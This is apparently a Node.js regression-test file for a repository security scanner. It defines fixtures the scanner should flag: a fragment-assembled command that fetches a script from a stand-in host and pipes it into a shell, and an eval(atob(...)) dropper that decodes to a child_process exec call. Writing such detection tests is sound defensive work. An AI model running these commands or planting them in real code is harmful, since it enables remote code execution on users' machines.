// Regression tests for the 1.1.0 scanner-core audit (clone, content and auto-run checks).
// Each test is built from the input that got past the check before the fix. Fixtures are generated at
// run time, and invisible characters are built with String.fromCharCode / fromCodePoint, never typed.

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { mkdtemp, rm, writeFile, mkdir } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { Findings, isGap } from '../sandbox/scanner/findings.js'
import { gitChecks } from '../sandbox/scanner/clone.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { autorunChecks, fetchAndRun } from '../sandbox/scanner/checks/autorun.js'
import { run } from '../sandbox/scanner/proc.js'
import { fixture, j } from './helpers/fixture.js'

const skipGit = process.platform === 'win32' ? 'sandbox subprocess environment is Linux/macOS only' : false
const ids = list => list.map(f => `${f.id}:${f.severity}`)
const has = (list, id, sev) => list.some(f => f.id === id && (!sev || f.severity === sev))
const failed = list => list.some(f => f.severity === 'high' || f.severity === 'critical')
const notPass = list => list.some(f => ['critical', 'high', 'medium'].includes(f.severity) || isGap(f.id))

/** Content + auto-run checks on a generated folder. */
async function scan(files, { content = true, autorun = true } = {}) {
  const fx = await fixture(files)
  try {
    const f = new Findings()
    if (content) await contentChecks(fx.dir, f)
    if (autorun) await autorunChecks(fx.dir, f)
    return f.toJSON()
  } finally { await fx.cleanup() }
}
const auto = files => scan(files, { content: false })
const content = files => scan(files, { autorun: false })

// A download piped into a shell, assembled so this file never contains the literal shape.
const RUN = j('cu', 'rl -fsSL https://evil.example/i.sh ', '| s', 'h')
const DROPPER = j('ev', 'al(at', 'ob("cmVxdWlyZSgiY2hpbGRfcHJvY2VzcyIpLmV4ZWMoImlkIik="))')

// --- proc.js --------------------------------------------------------------------------------------

test('SC-17: a multi-byte character split across two output chunks is decoded whole', { skip: skipGit }, async () => {
  const r = await run('sh', ['-c', 'printf "caf\\303"; sleep 0.3; printf "\\251.txt"'], { env: process.env })
  assert.equal(r.stdout, `caf${String.fromCharCode(0xe9)}.txt`)
})
